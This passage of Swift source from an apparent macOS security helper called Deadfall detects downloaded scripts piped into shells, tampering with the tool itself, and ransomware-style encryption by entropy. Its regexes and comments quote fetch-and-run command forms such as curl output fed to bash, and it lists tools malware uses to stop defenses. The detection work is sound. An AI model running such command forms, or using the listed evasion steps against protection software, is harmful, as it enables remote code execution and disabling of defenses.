    static func isDashC(_ w: String) -> Bool { w.hasPrefix("-") && !w.hasPrefix("--") && w.dropFirst().contains("c") }

    /// The program sudo runs, and its words. sudo -s or -i with nothing after runs a shell that reads its input.
    static func wrapped(_ words: [String]) -> (String, [String]) {
        var i = 0, shell = false
        while i < words.count, words[i].hasPrefix("-"), words[i] != "--" {
            let w = words[i].dropFirst()
            shell = shell || w.contains("s") || w.contains("i")
            i += ["u", "g", "h", "p", "C", "D", "R", "r", "t", "T", "U"].contains(where: { w == $0 }) ? 2 : 1   // -u root
        }
        if i < words.count, words[i] == "--" { i += 1 }
        return i < words.count ? (base(words[i]), Array(words[(i + 1)...])) : (shell ? "sh" : "", [])
    }

    /// A shell or osascript reading its script from its input: no -c, and no script file.
    static func readsStdin(_ name: String, _ words: [String], script: String?) -> Bool {
        guard script == nil else { return false }
        var skip = false                                                      // the value of -o posix, osascript -l JavaScript
        for w in words {
            if skip { skip = false; continue }
            if name == "osascript" {
                if w == "-l" || w == "-s" { skip = true; continue }
                if w == "-" { return true }
                if w.hasPrefix("-e") || !w.hasPrefix("-") { return false }
                continue
            }
            if ["-o", "+o", "-O", "+O"].contains(w) { skip = true; continue }
            if w == "-" || (w.hasPrefix("-") && !w.hasPrefix("--") && w.dropFirst().contains("s")) { return true }
            if isDashC(w) || !(w.hasPrefix("-") || w.hasPrefix("+")) { return false }
        }
        return true
    }

    /// The script file a shell was asked to run: its first word that isn't an option, unless -c came first.
    static func operand(_ args: [String]) -> String? {
        for w in args.dropFirst() {
            if isDashC(w) { return nil }
            if !(w.hasPrefix("-") || w.hasPrefix("+")) { return w }
        }
        return nil
    }

    static let doShellScript = Mask.re(#"do shell script\s+"((?:[^"\\]|\\.)*)""#)
    static let fetchedScript = Mask.re(#"(?:sh|bash|zsh|eval|source|(?:^|[\s;&|(])\.)\s+(?:-c\s+)?(?:<<<\s*)?["']?(?:\$\(|<\()\s*((?:\S*/)?(?:curl|wget|nscurl)\s[^)]*)\)"#)
    static let separators = Mask.re(#"&&|\|\||;|\n"#, anyCase: false)

    static func captures(_ re: NSRegularExpression, in s: String) -> [String] {
        re.matches(in: s, range: NSRange(s.startIndex..., in: s)).compactMap { Range($0.range(at: 1), in: s).map { String(s[$0]) } }
    }

    /// A shell command line: downloads whose output goes into a shell or osascript, base64 decoded into one, and a file fetched then run.
    static func scan(_ cmd: String, cwd: String = "") -> (fetches: [Fetch], decoded: Bool, ran: Bool) {
        var cmd = cmd
        cmd.makeContiguousUTF8()                    // once: a command from eslogger's JSON is read through NSString otherwise
        // Byte by byte: by Character, telling where each letter ends was most of the cost on a megabyte command line.
        // A shell splits words only at ASCII blanks anyway.
        func words(_ s: Substring) -> [String] {
            s.utf8.split(whereSeparator: { $0 == 32 || (9...13).contains($0) }).compactMap { w in
                var w = w
                while let c = w.first, c == 39 || c == 34 { w = w.dropFirst() }
                while let c = w.last, c == 39 || c == 34 { w = w.dropLast() }
                return w.isEmpty ? nil : String(Substring(w))
            }
        }
        var fetches: [Fetch] = [], decoded = false, ran = false, written: Set<String> = []
        // bash -c "$(curl -fsSL URL)", bash <(curl -s URL), bash <<< "$(curl …)", eval "$(curl …)", source <(curl …):
        // the download is the script.
        // Limit: curl URL | (sleep 3; bash) isn't read here: the ; splits it before the pipe is seen.
        // Only up to the last ): a capture ends at one, and a start after it read to the end and failed, once per start: an
        // hour on a megabyte of "sh $(curl " with none.
        let closed = cmd.utf8.lastIndex(of: UInt8(ascii: ")")).map { String(cmd[...$0]) } ?? ""
        for c in has(closed, "$(") || has(closed, "<(") ? captures(fetchedScript, in: closed) : [] {
            let w = words(Substring(c))
            fetches.append(Fetch(Array(w.dropFirst()), cwd: cwd, wget: base(w[0]) == "wget"))
        }
        // What follows finds only a fetcher's or a decoder's work: without one named, a long script isn't split up at all.
        guard ["curl", "wget", "base64", "openssl", "xxd"].contains(where: { has(cmd, $0) }) else { return (fetches, false, false) }
        let pipelines = Mask.sub(separators, cmd, "\u{0}").split(separator: "\u{0}")
        for p in pipelines {
            let stages = p.utf8.split(separator: UInt8(ascii: "|")).map { words(Substring($0)) }
            for (k, s) in stages.enumerated() {
                guard let first = s.first else { continue }
                let (tool, rest) = base(first) == "sudo" ? wrapped(Array(s.dropFirst())) : (base(first), Array(s.dropFirst()))
                let next = k + 1 < stages.count ? stages[k + 1] : []
                let into = next.first.map { base($0) == "sudo" ? wrapped(Array(next.dropFirst())).0 : base($0) }.map(interpreters.contains) ?? false
                if fetchers.contains(tool) {
                    let f = Fetch(rest, cwd: cwd, wget: tool == "wget")
                    if into { fetches.append(f) }
                    written.formUnion(f.outputs)
                } else if decodes(tool, rest), into {
                    decoded = true
                } else if [first, rest.first ?? ""].prefix(interpreters.contains(tool) ? 2 : 1).contains(where: {
                    written.contains(real($0)) || written.contains(real(cwd + "/" + ($0.hasPrefix("./") ? String($0.dropFirst(2)) : $0)))
                }) {
                    ran = true
                }
            }
        }
        return (fetches, decoded, ran)
    }
}

/// When Deadfall was set up on this Mac: when its system folder was made. Turning protection off leaves the folder.
let setupTime: Date? = {
    var st = stat()
    return stat(supportDir, &st) == 0 ? Date(timeIntervalSince1970: TimeInterval(st.st_birthtimespec.tv_sec)) : nil
}()

/// Downloaded through a browser or another app that marks downloads, since Deadfall was set up: the file carries the flag, or
/// sits on a disk image that came that way. A marked file whose status last changed before `since` was already on this Mac,
/// an app you had before Deadfall: nothing can set a file's status-change time back. A disk image's files carry whatever
/// times it was made with, so those always count.
// Limit: a download saved before Deadfall was set up and never opened runs unasked too; the scanner looks at those.
func isQuarantined(_ path: String, since: Date? = setupTime) -> Bool {
    var fs = statfs(), st = stat()
    if statfs(path, &fs) == 0 && fs.f_flags & UInt32(MNT_QUARANTINE) != 0 { return true }
    guard getxattr(path, "com.apple.quarantine", nil, 0, 0, XATTR_NOFOLLOW) >= 0 else { return false }
    guard let since, lstat(path, &st) == 0 else { return true }
    return TimeInterval(st.st_ctimespec.tv_sec) >= since.timeIntervalSince1970
}

/// A regular file and its version (inode and status-change time), as a key for what was read from it. nil: not a regular
/// file, which a signature check could wait on for good (a pipe planted at the path).
func versionKey(_ path: String) -> String? {
    var st = stat()
    guard !path.isEmpty, lstat(path, &st) == 0, st.st_mode & S_IFMT == S_IFREG else { return nil }
    return "\(path)|\(st.st_ino)|\(st.st_ctimespec.tv_sec).\(st.st_ctimespec.tv_nsec)"
}

/// Notarization by program file and version, so a program started in a loop is looked up once.
var notarizations: [String: Bool] = [:]
/// Apple checked this build for malware: a notarization ticket, stapled or already seen by macOS. No network lookup.
/// The ticket is found by the code hash, so the program's pages aren't hashed: the kernel checks those as they load. An app
/// whose program is a script has had its signature checked in full first (onExec asks who signed it).
func isNotarized(_ path: String) -> Bool {
    let key = versionKey(path)
    if let key, let n = notarizations[key] { return n }
    var code: SecStaticCode?, req: SecRequirement?
    guard key != nil || path.hasSuffix(".app"), SecStaticCodeCreateWithPath(URL(fileURLWithPath: path) as CFURL, [], &code) == errSecSuccess, let code,
          SecRequirementCreateWithString("notarized" as CFString, [], &req) == errSecSuccess else { return false }
    let n = SecStaticCodeCheckValidity(code, SecCSFlags(rawValue: kSecCSDoNotValidateResources | kSecCSDoNotValidateExecutable), req) == errSecSuccess
    if let key {
        if notarizations.count > 512 { notarizations = [:] }
        notarizations[key] = n
    }
    return n
}

/// The process at pid and the ones that started it, nearest first, up to n. Unsigned: path, name and group, no signature.
func ancestors(_ pid: Int32, _ n: Int = 5, signed: Bool = true) -> [Proc] {
    var out: [Proc] = [], p = pid
    while p > 1 && out.count < n {
        out.append(signed ? procAt(p) : { Proc(pid: p, exe: $0, platform: sealed($0)) }(execPath(p)))
        var info = proc_bsdinfo()
        guard proc_pidinfo(p, PROC_PIDTBSDINFO, 0, &info, Int32(MemoryLayout<proc_bsdinfo>.size)) > 0 else { break }
        out[out.count - 1].group = Int32(bitPattern: info.pbi_pgid)
        p = Int32(bitPattern: info.pbi_ppid)
    }
    return out
}

// MARK: - Self-protection

extension Engine {
    /// Apple tools a script uses to stop or reconfigure things. Being Apple's doesn't vouch for whoever drove them.
    static let controlTools: Set<String> = ["launchctl", "kill", "killall", "pkill", "tccutil", "sfltool", "defaults"]
    static let driverTools = stealerTools.union(controlTools)
    static let deleteTools = driverTools.union(["rm", "rmdir", "unlink", "find"])
    /// Apple's programs through which quitting or pausing Deadfall is you: Force Quit, the Dock and Activity Monitor.
    static let you: Set<String> = ["/System/Library/CoreServices/loginwindow.app/Contents/MacOS/loginwindow",
                                   "/System/Library/CoreServices/Dock.app/Contents/MacOS/Dock",
                                   "/System/Applications/Utilities/Activity Monitor.app/Contents/MacOS/Activity Monitor"]
    /// Signals that neither stop nor end a program.
    static let harmless: Set<Int32> = [0, SIGCONT, SIGCHLD, SIGWINCH, SIGINFO, SIGURG, SIGIO]
    /// macOS's agents that show your notifications and the "background item added" notice.
    static let notifiers: Set<String> = ["NotificationCenter", "BackgroundTaskManagementAgent", "BTMNotificationAgent"]
    static let installer = "/System/Library/PrivateFrameworks/PackageKit.framework/"

    enum Part { case app, system, data }

    var appExe: String { cfg.app.isEmpty ? "" : cfg.app + "/Contents/MacOS/Deadfall" }
    var dataDir: String { (cfg.home.hasSuffix("/") ? cfg.home : cfg.home + "/") + "Library/Application Support/Deadfall/" }

    /// Which of Deadfall's own pieces a path is. The app counts only in /Applications, where installing makes it root's:
    /// a copy you build elsewhere is yours to replace. The data folder's Cage.noindex and Tor run other code on purpose.
    func part(_ path: String) -> Part? {
        if cfg.app.hasPrefix("/Applications/") && (path == cfg.app || path.hasPrefix(cfg.app + "/")) { return .app }
        if [helperPath, plistPath, incidentsPath, statusPath, rootSettingsPath, supportDir].contains(path) { return .system }
        if path + "/" == dataDir || path.hasPrefix(dataDir + "deadfall.sqlite")
            || ["Rules", "Quarantine"].contains(where: { path == dataDir + $0 || path.hasPrefix(dataDir + $0 + "/") }) { return .data }
        return nil
    }

    /// Deadfall's app, by its signature rather than its path, so the self-test's copy in build/ counts too.
    func isApp(_ p: Proc) -> Bool {
        (!appExe.isEmpty && p.exe == appExe) || (p.signingID == "local.deadfall.app" && !ownTeam.isEmpty && p.teamID == ownTeam)
    }

    /// Inside the window opened by root writing the marker: you applying settings, installing or turning protection off.
    func applying(_ p: Proc, _ now: Date) -> Bool {
        guard p.group > 0 else { return false }
        if (applyingGroups[p.group] ?? .distantPast) > now { return true }
        // The marker's own event can be dropped in a flood, or come before this helper could see. Then the file itself says so,
        // for root's Apple tools only, and only this one, not its group: a setuid tool malware runs has root's rights too.
        return p.euid == 0 && p.platform && freshMarker(now)
    }

    /// The rules that keep Deadfall itself from being stopped, blinded or changed. nil: not about Deadfall, or allowed.
    func tamper(_ event: [String: Any], _ actor: Proc, now: Date) -> (Proc, Verdict)? {
        guard actor.pid != getpid() else { return nil }
        func path(_ v: Any?) -> String? { (v as? [String: Any])?["path"] as? String }
        func hit(_ p: Proc, _ title: String, _ detail: String, freeze: Bool = true, severity: Severity = .critical, target: String = "") -> (Proc, Verdict) {
            (p, Verdict(rule: "tamper", severity: severity, title: title, detail: detail, freeze: freeze, target: target))
        }

        // Root writing the marker opens the window for the script that wrote it.
        // Written, not read (anything as root can open it to look), and by a shell: Deadfall's scripts
        // write it with `echo >`. Not `: >`: making a new file sends no open, and closing it empty isn't "modified", so
        // 0.9.1 never saw its own marker and caught Deadfall's Turn off, Apply and updates as tampering.
        let wrote = ((event["open"] as? [String: Any])?["fflag"] as? Int ?? 0) & 0x2 != 0 || (event["close"] as? [String: Any])?["modified"] as? Bool == true
        if let f = (event["open"] as? [String: Any])?["file"] ?? (event["close"] as? [String: Any])?["target"],
           path(f) == markerPath, actor.euid == 0, actor.group > 1, wrote, actor.platform, sealed(actor.exe), Self.shells.contains(actor.tool) {
            applyingGroups[actor.group] = now.addingTimeInterval(120)
            return nil
        }
        // Removing it closes the window again: the script is done, and its group number can't be borrowed afterwards.
        if let u = event["unlink"] as? [String: Any], path(u["target"]) == markerPath, actor.euid == 0 {
            applyingGroups[actor.group] = nil
            return nil
        }

        if let s = event["signal"] as? [String: Any] {
            return onSignal(actor, Proc(s["target"]), Int32(truncatingIfNeeded: s["sig"] as? Int ?? 0), now)
        }
        if let s = event["proc_suspend_resume"] as? [String: Any], s["type"] as? Int == 0 {        // 0 suspend, 1 resume
            return onSignal(actor, Proc(s["target"]), SIGSTOP, now)
        }

        if let exec = event["exec"] as? [String: Any] {
            let args = exec["args"] as? [String] ?? []
            var t = Proc(exec["target"])
            t.args = args
            let sub = args.dropFirst().first?.lowercased() ?? ""
            guard Self.controlTools.contains(t.tool), args.dropFirst().joined(separator: " ").lowercased().contains("deadfall"),
                  !applying(t, now),
                  !(t.tool == "launchctl" && ["asuser", "print", "list", "blame", "help", "version"].contains(sub)),     // asuser: how the helper reopens the app
                  !(t.tool == "defaults" && !args.contains(where: { ["write", "delete", "rename", "import"].contains($0) }))
            else { return nil }
            return hit(t, "\(t.name) was used against Deadfall", "\(masked(args).joined(separator: " ")) tries to stop or change Deadfall from outside it. Deadfall froze what ran it.", target: t.exe)
        }

        if let t = event["tcc_modify"] as? [String: Any] {
            let service = t["service"] as? String ?? "", identity = t["identity"] as? String ?? ""
            guard service.contains("AllFiles"), identity.contains("local.deadfall"),
                  t["update_type"] as? Int == 3 || t["right"] as? Int == 0 else { return nil }          // deleted, or switched to denied
            let by = (t["instigator"] as? NSDictionary).map { Proc($0) } ?? actor
            guard !applying(by, now) else { return nil }
            let settings = by.platform && ![by.name, by.tool].contains(where: Self.driverTools.contains)   // System Settings or tccd: you, most likely
            return hit(by, "Full Disk Access for Deadfall's helper was turned off" + (by.exe.isEmpty ? "" : " by \(by.name)"),
                       "The helper keeps watching until it restarts, then it can't see file activity. Turn it back on in System Settings, Privacy & Security, Full Disk Access.",
                       freeze: !settings, severity: settings ? .high : .critical, target: identity)
        }

        if let b = event["btm_launch_item_remove"] as? [String: Any] {
            let item = b["item"] as? [String: Any] ?? [:]
            let what = [item["item_url"], item["app_url"], path((b["app"] as? [String: Any])?["executable"])].compactMap { $0 as? String }
            let by = (b["instigator"] as? NSDictionary).map { Proc($0) } ?? actor
            // Its own items, by path: the app, its program, the helper and its LaunchDaemon. Not the fire drill's fake agent,
            // which the drill takes away itself.
            let own = [cfg.app, appExe, helperPath, plistPath].filter { !$0.isEmpty }
            guard what.contains(where: { w in Self.filePath(w).map(own.contains) == true }), !ours(by),
                  !applyingGroups.values.contains(where: { $0 > now }) else { return nil }
            return hit(by, "Deadfall will no longer start at login", "\(what.first ?? "Deadfall") was removed from the items macOS starts on its own" + (by.exe.isEmpty ? "." : ", by \(by.name)."),
                       freeze: false, severity: .high, target: what.first ?? "")
        }

        // Changing Deadfall's files: its app, its helper and startup file, its records, and its scan memory, rules and quarantine.
        let paths: [String]
        if let c = event["close"] as? [String: Any] {
            guard c["modified"] as? Bool == true, let p = path(c["target"]) else { return nil }
            paths = [p]
        } else if let r = event["rename"] as? [String: Any] {
            paths = [path(r["source"]), Self.renamedTo(r)].compactMap { $0 }
        } else if let l = (event["link"] ?? event["clone"]) as? [String: Any] {
            // A hard link to one of Deadfall's files lets its writes show under another name; a clone drops a file in unwritten.
            let into = path(l["target_dir"]).map { $0 + "/" + (l["target_filename"] as? String ?? l["target_name"] as? String ?? "") }
            paths = [event["link"] != nil ? path(l["source"]) : nil, into].compactMap { $0 }
        } else if let k = ["unlink", "truncate", "setmode", "setowner", "setflags", "setacl"].first(where: { event[$0] != nil }),
                  let p = path((event[k] as? [String: Any])?["target"]) {
            paths = [p]
        } else { return nil }
        guard let (touched, what) = paths.lazy.compactMap({ p in self.part(p).map { (p, $0) } }).first,
              !applying(actor, now),
              !(actor.euid == 0 && actor.platform && actor.exe.hasPrefix(Self.installer)),              // Apple's Installer, updating Deadfall
              !(what == .data && (ours(actor) || ours(procAt(actor.ppid))))                             // Deadfall, and yarac compiling its rules
        else { return nil }
        // Limit: Homebrew's yara and yarac are user-writable, so a trojaned yarac gets the same allowance as Deadfall.
        // Root moving the app gets an alert: Finder asking for your password to move it does the same.
        return hit(actor, "\(actor.name) tried to tamper with Deadfall", "\(actor.exe) changed \(touched), part of Deadfall. Malware does this to switch off what would catch it.",
                   freeze: !(actor.euid == 0 && what == .app), target: touched)
    }

    /// Signals: stopping or ending Deadfall or its helper, and letting a frozen program go behind your back.
    func onSignal(_ s: Proc, _ t: Proc, _ sig: Int32, _ now: Date) -> (Proc, Verdict)? {
        guard sig != 0, s.pid != getpid() else { return nil }
        // Letting a catch go or ending it reaches what it set loose: from Deadfall or root (its password fallback), or
        // anything ending the program caught itself.
        if sig == SIGKILL || sig == SIGCONT, let id = catchOf(t),
           ours(s) || (s.euid == 0 && s.pid != 1) || (sig == SIGKILL && t.pid == id) { settle(id, sig) }
        // Frozen on its own: part of a catch's family, or a catch that shares its group with something Deadfall can't stop.
        let member = sig == SIGCONT && (frozenMember(t) || frozenProcs[t.pid].map { f in t.start.map { $0 == f } ?? true } == true)
        if sig == SIGCONT, member || (t.group > 1 && frozenGroups[t.group] != nil) {
            // The number reused: a new program has it. Not just the leader gone, which killing it does; macOS never gives a
            // group's number out again while it still has members.
            if !member, let leader = frozenGroups[t.group], case let now = execPath(t.group), now != leader, !now.isEmpty { frozenGroups[t.group] = nil; return nil }
            if ours(s) { frozenGroups[t.group] = nil; frozenProcs[t.pid] = nil; return nil }              // you pressed Let it continue
            // Root, such as the password fallback for that. Not launchd: any program can ask it to signal its own jobs (launchctl kill).
            if s.euid == 0 && s.pid != 1 { frozenProcs[t.pid] = nil; return nil }
            var v = Verdict(rule: "tamper", severity: .critical, title: "\(s.name) tried to unfreeze \(t.name)",
                            detail: "\(s.exe) tried to let \(t.name) continue behind your back. Deadfall froze it again.", freeze: s.pid != 1, target: t.exe)
            if member { v.restop = t.pid } else { v.refreeze = t.group }
            // The shell that started it: fg, or closing its Terminal window, which wakes stopped jobs to hang them up. That's
            // you, or code that was never frozen anyway, so it stays frozen quietly and the shell is left alone. A shell by its
            // signature too: a copy of kill named zsh isn't one.
            if s.platform && [s.name, s.tool].allSatisfy(Self.shells.contains) && s.pid == t.ppid {
                v.severity = .low; v.freeze = false
                v.title = "\(t.name) stays frozen"
                v.detail = "\(s.name), the shell that started it, tried to let it continue. Decide what happens to it in Deadfall."
            }
            return (s, v)
        }
        // Pausing the agents that show "background item added" and every notification, Deadfall's alerts too, while a login
        // item goes in: PamStealer does. A pause only: setup scripts restart Notification Center with killall all the time.
        if [SIGSTOP, SIGTSTP, SIGTTIN, SIGTTOU].contains(sig), t.platform, sealed(t.exe), Self.notifiers.contains(t.name),
           s.pid != 1, !ours(s), !Self.service(s), !Self.typedByYou(s, ancestry(s.ppid)) {
            var v = Verdict(rule: "tamper", severity: .critical, title: "\(s.name) paused your Mac's notifications",
                            detail: "\(s.exe) paused \(t.name), so you wouldn't see what it does next, such as adding a login item, or Deadfall's alerts. Deadfall resumed it.",
                            freeze: true, target: t.exe)
            v.resume = t.pid
            return (s, v)
        }
        let toApp = isApp(t), toHelper = t.exe == selfExe || (esPID > 0 && t.pid == esPID)      // this helper's eslogger, not one you run
        guard toApp || toHelper, !Self.harmless.contains(sig), s.pid != 1, !ours(s), !applying(s, now) else { return nil }
        // Force Quit, the Dock and Activity Monitor are you. Any other Apple program gets an alert, and its script and kill
        // tools are frozen: they say nothing about who drove them. Known by signature as well as name: a copy of kill keeps
        // Apple's signature under any name, and pkill saved as pgrep still kills.
        let apple = s.platform && ![s.name, s.tool].contains(where: Self.driverTools.contains)
        if toApp && s.platform && Self.you.contains(s.exe) { return nil }
        let stop = [SIGSTOP, SIGTSTP, SIGTTIN, SIGTTOU].contains(sig)
        // Apple's own services stopping the helper get an alert: freezing one of them could hang the Mac.
        var v = Verdict(rule: "tamper", severity: .critical, title: "\(s.name) tried to stop \(toApp ? "Deadfall" : "Deadfall's helper")",
                        detail: "\(s.exe) sent \(t.name) a signal to \(stop ? "pause" : "quit") it. " + (toApp ? (stop ? "Deadfall resumed itself." : "Deadfall opened itself again.") : (stop ? "Deadfall resumed it." : "macOS starts it again on its own.")),
                        freeze: !apple, target: t.exe)
        if stop { v.resume = t.pid }
        return (s, v)
    }

    /// The fire drill's fake password prompt: wrapped in `if false`, it drives nothing. Run by the drill, it doesn't make
    /// Apple's apps suspect: it did, and the next ten minutes froze Safari and Passwords reading your keychain. Only these
    /// exact arguments: the drill can be started under any name, so anything else it runs counts like anyone's.
    static let drillPrompt = ["/usr/bin/osascript", "-e", "if false then display dialog \"Deadfall drill\" default answer \"\" with hidden answer"]

    /// Whether starting it makes Apple's apps suspect for ten minutes (`appleService`): osascript or a script host can drive them.
    static func taints(_ t: Proc, args: [String]?, byDrill: Bool) -> Bool {
        (t.tool == "osascript" || scriptHost(t)) && !(byDrill && t.tool == "osascript" && args == drillPrompt)
    }

    /// The fire drill in Deadfall's locked app.
    func drill(_ p: Proc) -> Bool { isDrill(p, app: cfg.app, locked: rootOnly) }

    /// Deadfall's own code: this helper, or the installed app while only root can change it. Not its team: on a Mac where
    /// codesign uses your signing key without asking, anything running as you can sign itself as Deadfall's.
    /// Limit: a copy you run from build/ isn't Deadfall here, so with protection on, it gets caught writing the data folder.
    /// In Applications, every folder down to the program must be root's: otherwise an admin could rebuild Contents/MacOS
    /// around another program of Deadfall's, like the drill, and run that as Deadfall.
    func ours(_ p: Proc) -> Bool {
        guard p.signingID.hasPrefix("local.deadfall."), !p.exe.isEmpty else { return false }
        if p.exe == selfExe { return true }
        return p.exe == appExe && p.signingID == "local.deadfall.app"
            && (!cfg.app.hasPrefix("/Applications/")       // outside Applications it's yours to change anyway
                || [cfg.app, cfg.app + "/Contents", cfg.app + "/Contents/MacOS", appExe].allSatisfy(rootOnly))
    }
}

/// Groups allowed to change Deadfall's pieces, until when: the scripts that wrote the marker.
var applyingGroups: [Int32: Date] = [:]

/// When the first event came: until then the helper is only starting, however long eslogger has been up.
var seeing: Date?

/// Whether the marker is there, root's and written in the last two minutes. Only root can write in its folder, and root
/// could open the window anyway.
func freshMarker(_ now: Date, path: String = markerPath, owner: uid_t = 0) -> Bool {
    var st = stat()
    guard lstat(path, &st) == 0, st.st_mode & S_IFMT == S_IFREG, st.st_uid == owner else { return false }
    let age = now.timeIntervalSince1970 - Double(st.st_mtimespec.tv_sec)
    return age > -5 && age < 120            // not one dated ahead, which would never grow old
}

/// Startup items already reported, each as where it is and who signed it, so an app registering its login item again
/// each time it starts (AdGuard, OONI Probe) isn't news. Only programs signed by a developer Apple knows, or by Apple, are
/// remembered: a different developer's program in the same place, or one somewhere new, is reported again, and an ad hoc,
/// unsigned or hidden one every time. Kept across restarts in a file only root can change; the self-test writes none.
let knownStartupPath = supportDir + "/startup-known"
var knownStartup = Set<String>()
var knownStartupFile: String?

func rememberStartup(_ key: String) {
    guard knownStartup.count < 2000 else { return }                 // full: everything new is reported, as before
    knownStartup.insert(key)
    if let f = knownStartupFile { _ = append(f, Data((key + "\n").utf8)) }
}

func loadKnownStartup() {
    knownStartupFile = knownStartupPath
    let fd = Darwin.open(knownStartupPath, O_RDONLY | O_NOFOLLOW | O_NONBLOCK | O_CLOEXEC)
    guard fd >= 0 else { return }
    defer { close(fd) }
    var st = stat()
    guard fstat(fd, &st) == 0, st.st_mode & S_IFMT == S_IFREG, st.st_uid == 0, st.st_mode & 0o022 == 0, st.st_size < 1 << 20 else { return }
    let text = String(decoding: FileHandle(fileDescriptor: fd).readDataToEndOfFile(), as: UTF8.self)
    knownStartup = Set(text.split(separator: "\n").prefix(2000).map(String.init))
}
/// Process groups the Cage started. A group's number can't be handed out again while any process is in it, and the event
/// loop drops emptied ones every half minute.
var cageGroups = Set<Int32>()

/// macOS's own read-only volume, where everything is Apple's.
func sealed(_ path: String) -> Bool {
    ["/System/", "/usr/", "/bin/", "/sbin/"].contains(where: path.hasPrefix) && !path.hasPrefix("/usr/local/")
}

/// A running process as an event would describe it. Its team comes unchecked from its signature; callers that trust it check it.
/// Whether the file at a running program's path is still the code it runs. Renaming another file over a running program
/// leaves macOS naming the old path, so the signature read there would be the newcomer's: a program could borrow a
/// signed terminal's that way, and be spared as one. macOS compares the two for us.
func runsWhatsOnDisk(_ pid: Int32) -> Bool {
    var code: SecCode?
    guard SecCodeCopyGuestWithAttributes(nil, [kSecGuestAttributePid: pid] as CFDictionary, [], &code) == errSecSuccess, let code
    else { return false }
    return SecCodeCheckValidity(code, [], nil) == errSecSuccess
}

func procAt(_ pid: Int32) -> Proc {
    let exe = execPath(pid)
    var p = Proc(pid: pid, exe: exe, platform: sealed(exe))
    var code: SecStaticCode?, info: CFDictionary?
    if isCode(exe), runsWhatsOnDisk(pid), SecStaticCodeCreateWithPath(URL(fileURLWithPath: exe) as CFURL, [], &code) == errSecSuccess, let code,
       SecCodeCopySigningInformation(code, SecCSFlags(rawValue: kSecCSSigningInformation), &info) == errSecSuccess, let d = info as? [String: Any] {
        p.signingID = d[kSecCodeInfoIdentifier as String] as? String ?? ""
        p.teamID = d[kSecCodeInfoTeamIdentifier as String] as? String ?? ""
    }
    return p
}

// MARK: - Ransomware

/// Counts, per process group, files in the user's folders that were just written and now read as ciphertext.
final class WriteWatch {
    static let window: TimeInterval = 20
    static let threshold = 8
    /// Apple tools a ransomware script can drive. Other Apple processes (Photos, iCloud) are trusted.
    static let scriptable: Set<String> = ["openssl", "python3", "perl", "ruby", "osascript", "node", "bash", "sh", "zsh",
                                          "cp", "ditto", "dd", "cat", "tee", "aa"]
    /// Formats that aren't compressed: a header of one of these on a scrambled body is ransomware dressing its output up.
    static let plainMagics: [[UInt8]] = [Array("SQLite format 3".utf8), [0xCF, 0xFA, 0xED, 0xFE], [0xCA, 0xFE, 0xBA, 0xBE]]
    /// File formats that are compressed by design, so high entropy is normal. Checked against the first bytes.
    static let magics: [[UInt8]] = [
        [0x50, 0x4B], [0x1F, 0x8B], [0x89, 0x50, 0x4E, 0x47], [0xFF, 0xD8, 0xFF], [0x37, 0x7A, 0xBC, 0xAF],
        [0xFD, 0x37, 0x7A, 0x58, 0x5A], [0x28, 0xB5, 0x2F, 0xFD], [0x1A, 0x45, 0xDF, 0xA3], [0x49, 0x49, 0x2A, 0x00],
        [0x4D, 0x4D, 0x00, 0x2A], [0xCF, 0xFA, 0xED, 0xFE], [0xCA, 0xFE, 0xBA, 0xBE],
    ] + ["%PDF", "GIF8", "RIFF", "OggS", "fLaC", "ID3", "Rar!", "BZh", "bplist", "SQLite format 3", "encrcdsa", "8BPS", "wOF", "xar!"]
        .map { Array($0.utf8) }

    private var seen: [Int32: [String: Date]] = [:]

    /// Records a ciphertext write and returns how many distinct files this process wrote in the window.
    func record(_ pid: Int32, _ path: String, now: Date = Date()) -> Int {
        if seen.count > 512 { seen = seen.filter { $0.value.values.contains { now.timeIntervalSince($0) < Self.window } } }
        var files = seen[pid, default: [:]].filter { now.timeIntervalSince($0.value) < Self.window }
        files[path] = now
        seen[pid] = files
        return files.count
    }

    func take(_ pid: Int32) -> [String] { (seen.removeValue(forKey: pid) ?? [:]).keys.sorted() }

    static func looksEncrypted(_ path: String) -> Bool {
        let fd = Darwin.open(path, O_RDONLY | O_NOFOLLOW | O_NONBLOCK | O_CLOEXEC)
        guard fd >= 0 else { return false }
        defer { close(fd) }
        var st = stat()
        guard fstat(fd, &st) == 0, st.st_mode & S_IFMT == S_IFREG else { return false }
        var buf = [UInt8](repeating: 0, count: 4096)
        let n = read(fd, &buf, buf.count)
        guard n >= 2048 else { return false }            // entropy of fewer bytes is too noisy
        let head = buf.prefix(n)
        if plainMagics.contains(where: head.starts(with:)) { return entropy(head.dropFirst(64)) > 7.8 }
        if magics.contains(where: head.starts(with:)) || head.dropFirst(4).starts(with: Array("ftyp".utf8)) { return !genuine(head) }
        let e = entropy(head)                             // random data scores ~7.95 at 4 KB; text and code score under 6
        if e > 7.8 { return true }
        // Encrypting only every other block leaves the start readable: a text file that's random halfway through.
        guard e < 6, st.st_size >= 65_536 else { return false }
        let m = pread(fd, &buf, buf.count, off_t(st.st_size / 2))
        return m >= 2048 && entropy(buf.prefix(m)) > 7.8
    }

    /// A compressed format's header that holds up: a zip entry's name is text, a PNG's first chunk is IHDR. A header
    /// stuck on random data, to pass as one, doesn't.
    static func genuine(_ head: ArraySlice<UInt8>) -> Bool {
        let b = Array(head)
        if b.starts(with: [0x50, 0x4B, 3, 4]) {
            guard b.count > 30 else { return false }
            let n = Int(b[26]) | Int(b[27]) << 8
            return n > 0 && n <= 512 && 30 + n <= b.count && b[30..<(30 + n)].allSatisfy { $0 >= 0x20 && $0 != 0x7F }
        }
        if b.starts(with: [0x89, 0x50, 0x4E, 0x47]) { return b.count > 16 && Array(b[12..<16]) == Array("IHDR".utf8) }
        // An installer package (xar): a 28-byte version 1 header, then its zlib-packed table of contents.
        if b.starts(with: Array("xar!".utf8)) { return b.count > 29 && Array(b[4..<8]) == [0, 0x1C, 0, 1] && b[28] == 0x78 }
        return true
    }

    static func entropy(_ bytes: ArraySlice<UInt8>) -> Double {
        var counts = [Int](repeating: 0, count: 256)
        for b in bytes { counts[Int(b)] += 1 }
        let n = Double(bytes.count)
        return counts.reduce(0.0) { $1 == 0 ? $0 : $0 - Double($1) / n * log2(Double($1) / n) }
    }
}

// MARK: - Response

func execPath(_ pid: Int32) -> String {
    var buf = [CChar](repeating: 0, count: 4096)
    return proc_pidpath(pid, &buf, UInt32(buf.count)) > 0 ? String(cString: buf) : ""
}

/// This helper, wherever it was started from.
let selfExe = execPath(getpid())
/// The developer team that signed this helper, and so Deadfall. Empty for an ad-hoc build.
let ownTeam: String = { guard let s = signer(selfExe), !["apple", "adhoc", "self-signed"].contains(s) else { return "" }; return s }()
/// The eslogger this helper reads, once started.
